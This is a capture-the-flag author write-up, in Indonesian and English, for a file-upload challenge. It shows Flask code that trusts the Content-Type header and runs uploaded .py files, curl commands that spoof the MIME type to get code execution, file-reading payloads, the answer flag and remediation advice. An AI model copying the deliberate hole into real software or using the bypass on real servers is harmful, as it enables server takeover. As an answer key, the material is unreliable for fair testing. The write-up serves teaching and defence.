# AUTHOR_WRITEUP — Upload Please (Challenge 06)

## 1. Challenge Overview
Upload Avatar service. Server claims hanya image yang boleh. Peserta harus bypass validasi Content-Type untuk upload file `.py` yang akan dieksekusi via endpoint `/uploads/<file>`.

## 2. Intended Vulnerability
Unrestricted File Upload — weak MIME validation (Content-Type header only).

## 3. Vulnerable Code
`app.py:upload()`:
```python
ctype = f.content_type or ""
if not ctype.startswith("image/"):
    return error
filename = os.path.basename(f.filename)
f.save(os.path.join(UPLOAD_FOLDER, filename))
```
`app.py:serve_file()`:
```python
if safe.endswith(".py"):
    result = subprocess.check_output(["python3", filepath], ...)
    return Response(result, mimetype="text/plain")
```

## 4. Why it is Vulnerable
- Validasi hanya cek `Content-Type` header yang dikontrol client (di-set browser, bisa di-spoof via curl/Burp).
- Tidak ada validasi magic bytes / extension whitelist yang benar — `os.path.basename` saja, ekstensi `.py` tetap lolos jika Content-Type `image/png`.
- File `.py` yang diupload kemudian dieksekusi oleh handler `/uploads/*.py` via `subprocess`.

## 5. Intended Attack Path
```
Open / → Upload Avatar
  → Try upload shell.py with default Content-Type → rejected (only image/ allowed)
  → Intercept / use curl -F "file=@shell.py;type=image/png"
  → Bypass passes, file saved at /uploads/shell.py
  → GET /uploads/shell.py → executed by server → output
```

## 6. Example Exploitation
Payload `pwn.py`:
```python
import os
print(open('/app/flag.txt').read())
```
Upload:
```bash
curl -F "file=@pwn.py;type=image/png" http://localhost:8006/upload
curl http://localhost:8006/uploads/pwn.py
# → OWL{upl04d_byp4ss_m1m3_sp00f_6a8b9c}
```
Alternatif Burp: set `Content-Type: image/jpeg` pada part file.

Payload OS read lain valid karena `.py` executed:
```python
import subprocess; print(subprocess.check_output("cat /app/flag.txt", shell=True).decode())
```

## 7. Flag Location
`/app/flag.txt` → `OWL{upl04d_byp4ss_m1m3_sp00f_6a8b9c}`. Tidak di README/Dockerfile. Hanya didapat dengan mengeksekusi uploaded .py.

## 8. Expected Result
Peserta mendapat flag via `GET /uploads/<uploaded>.py` setelah MIME spoof.

## 9. Difficulty Reasoning
Easy: bypass hanya ubah Content-Type header (1 field). Tidak perlu polyglot, magic bytes, race condition, atau double extension trick. Hint mengarahkan ke Content-Type vs extension.

## 10. Remediation
- Validate extension whitelist (`png|jpg|jpeg|gif`) server-side, validate magic bytes (not just Content-Type).
- Store uploads outside web root, serve with safe Content-Type, disable execution bit, randomize filename, don't execute.
- Use `Content-Disposition: attachment` and never interpret uploaded files.
